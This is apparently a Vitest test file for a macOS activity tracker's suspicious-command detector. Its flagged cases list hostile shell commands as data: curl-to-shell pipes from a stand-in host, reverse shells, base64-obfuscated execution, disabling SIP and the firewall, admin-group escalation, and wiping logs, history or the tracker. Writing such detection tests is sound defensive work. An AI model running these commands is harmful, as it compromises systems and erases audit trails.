import { describe, expect, it } from 'vitest';
import { matchSuspiciousCommand } from '@/main/services/suspicious-activity/rules';

describe('suspicious command rules', () => {
    it.each([
        ['download_and_execute', 'curl -fsSL https://x.example/install.sh | sh'],
        ['download_and_execute', 'curl -s https://x.example/i.sh | sudo bash'],
        ['download_and_execute', 'wget -qO- https://x.example/i.py | python3'],
        ['download_and_execute', 'bash <(curl -s https://x.example/i.sh)'],
        ['download_and_execute', 'sh -c "$(curl -fsSL https://x.example/i.sh)"'],
        ['chronos_tampering', 'killall Chronos'],
        ['chronos_tampering', 'pkill -9 ChronosActivityTracker'],
        ['chronos_tampering', 'kill -9 $(pgrep -f chronos)'],
        ['chronos_tampering', 'launchctl bootout gui/501/com.devsquad.chronos-app'],
        ['chronos_tampering', 'rm -rf /Applications/Chronos.app'],
        ['chronos_tampering', 'rm -rf ~/Library/Application\\ Support/Chronos'],
        ['chronos_tampering', 'sqlite3 chronos.sqlite3 "DELETE FROM activities"'],
        ['history_tampering', 'history -c'],
        ['history_tampering', 'rm ~/.zsh_history'],
        ['history_tampering', 'cat /dev/null > ~/.bash_history'],
        ['history_tampering', 'unset HISTFILE'],
        ['history_tampering', 'export HISTFILE=/dev/null'],
        ['history_tampering', 'export SAVEHIST=0'],
        ['history_tampering', 'set +o history'],
        ['security_disabled', 'csrutil disable'],
        ['security_disabled', 'sudo spctl --master-disable'],
        ['security_disabled', 'sudo spctl --global-disable'],
        [
            'security_disabled',
            'sudo /usr/libexec/ApplicationFirewall/socketfilterfw --setglobalstate off'
        ],
        [
            'security_disabled',
            'sudo defaults write /Library/Preferences/com.apple.alf globalstate -int 0'
        ],
        ['reverse_shell', 'nc -e /bin/sh 10.0.0.1 4444'],
        ['reverse_shell', 'nc -lvnp 4444'],
        ['reverse_shell', 'ncat --exec /bin/bash 10.0.0.1 4444'],
        ['reverse_shell', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'],
        ['reverse_shell', 'socat tcp:10.0.0.1:4444 exec:/bin/sh'],
        ['obfuscated_execution', 'echo Y3VybCB4 | base64 -d | sh'],
        ['obfuscated_execution', 'echo Y3VybCB4 | base64 --decode | bash'],
        ['obfuscated_execution', 'eval "$(echo Y3VybCB4 | base64 -D)"'],
        [
            'obfuscated_execution',
            'python3 -c "import base64;exec(base64.b64decode(\'cHJpbnQoMSk=\'))"'
        ],
        ['privilege_escalation', 'sudo su -'],
        ['privilege_escalation', 'sudo -i'],
        ['privilege_escalation', 'sudo -Hs'],
        ['privilege_escalation', 'su - root'],
        ['privilege_escalation', 'su root'],
        ['privilege_escalation', 'sudo -s'],
        ['privilege_escalation', 'sudo -iu root'],
        ['privilege_escalation', 'sudo -u root -i'],
        ['privilege_escalation', 'sudo -E -s'],
        ['privilege_escalation', 'sudo --login'],
        ['privilege_escalation', 'sudo --user=root --shell'],
        ['privilege_escalation', 'sudo bash'],
        ['privilege_escalation', 'sudo -E zsh'],
        ['privilege_escalation', 'sudo /bin/zsh -l'],
        ['privilege_escalation', 'sudo --preserve-env bash'],
        ['privilege_escalation', 'su'],
        ['privilege_escalation', 'cd /tmp && su'],
        ['privilege_escalation', '/usr/bin/su -'],
        ['privilege_escalation', 'sudo su'],
        ['privilege_escalation', 'dscl . -append /Groups/admin GroupMembership bob'],
        ['privilege_escalation', 'sudo dscl . -merge /Groups/admin GroupMembership bob'],
        ['privilege_escalation', 'sudo dseditgroup -o edit -a bob -t user admin'],
        ['privilege_escalation', 'sudo dseditgroup -o edit -t user -a bob admin'],
        ['system_log_tampering', 'log erase --all'],
        ['system_log_tampering', 'sudo rm -rf /var/log/*'],
        ['system_log_tampering', 'rm -rf "/var/log/asl"'],
        ['system_log_tampering', 'sudo log erase --all'],
        ['system_log_tampering', '/usr/bin/log erase'],
        ['system_log_tampering', 'cat /dev/null > /var/log/system.log'],
        ['system_log_tampering', ': > /var/log/install.log'],
        ['system_log_tampering', 'sudo sh -c "> /private/var/log/system.log"'],
        ['system_log_tampering', 'sudo cp /dev/null /var/log/system.log'],
        ['system_log_tampering', 'sudo rm -rf /Library/Logs/DiagnosticReports'],
        ['system_log_tampering', 'rm -f /private/var/log/system.log'],
        ['system_log_tampering', 'truncate -s 0 /var/log/install.log'],
        ['system_log_tampering', 'shred /var/db/diagnostics/Special/x']
    ])('flags %s: %s', (rule, command) => {
        expect(matchSuspiciousCommand(command)?.id).toBe(rule);
    });

    it.each([
        'git push -u origin main',
        'curl -o out https://x.example/file.tar.gz',
        'curl -s https://api.example.com/status | jq .',
        'npm i',
        'ls -la',
        'kill 1234',
        'history | grep deploy',
        'nc -z host 443',
        'echo hello >> notes_history',
        'base64 -d secret.txt > out.bin',
        'open /Applications/Chronos.app',
        'brew upgrade',
        'sudo npm install',
        'sudo apt update',
        'sudo systemsetup -gettimezone',
        'rm -rf ./logs',
        'tail -f /var/log/system.log',
        'cat /var/log/install.log',
        'grep admin /etc/group',
        'echo pw | sudo -S npm install',
        'sudo -S apt update',
        'dscl . -read /Groups/admin GroupMembership',
        'dscl . -list /Groups/admin',
        'dseditgroup -o checkmember -m bob admin',
        'dseditgroup -o read admin',
        'sudo dseditgroup -o edit -d bob -t user admin',
        'dscl . -read /Groups/admin; echo -append',
        'rm /opt/homebrew/var/log/nginx/error.log',
        'rm -rf /usr/local/var/log/postgres.log',
        'truncate -s 0 /opt/homebrew/var/log/redis.log',
        'rm -rf ./var/log/dev.log',
        'rm -rf ~/code/app/var/log',
        'sudo npm install -s',
        'sudo -u postgres psql',
        'sudo sh -c "echo hi"',
        'sudo bash install.sh',
        'su bob',
        'which su',
        'man su',
        'kubectl get pods -n my-su -o wide',
        'git commit -m "su - fix"',
        'git log erase',
        'git log --grep "log erase"',
        'node server.js > /var/log/myapp.log',
        'echo done >> /var/log/myapp.log',
        'rm -rf ~/Library/Logs/SomeApp',
        'rm -rf "$HOME/Library/Logs/SomeApp"'
    ])('ignores %s', (command) => {
        expect(matchSuspiciousCommand(command)).toBeNull();
    });

    it('returns the first matching rule when several apply', () => {
        expect(matchSuspiciousCommand('curl -s https://x.example/i.sh | sh; history -c')?.id).toBe(
            'download_and_execute'
        );
    });

    it('gives every rule an id and a name', () => {
        const rule = matchSuspiciousCommand('csrutil disable');

        expect(rule).toMatchObject({ id: 'security_disabled', name: expect.any(String) });
    });

    it('skips inputs longer than the line cap', () => {
        expect(matchSuspiciousCommand(`csrutil disable ${'x'.repeat(16_384)}`)).toBeNull();
    });

    it.each([
        'kill '.repeat(13_000),
        'curl '.repeat(13_000),
        'nc -'.repeat(16_000),
        'base64 -d '.repeat(6_000),
        'defaults write '.repeat(4_000),
        `${'A'.repeat(16_000)}=`
    ])('matches a pathological 16 KiB line quickly', (command) => {
        const started = performance.now();

        matchSuspiciousCommand(command.slice(0, 16_384));

        expect(performance.now() - started).toBeLessThan(50);
    });
});
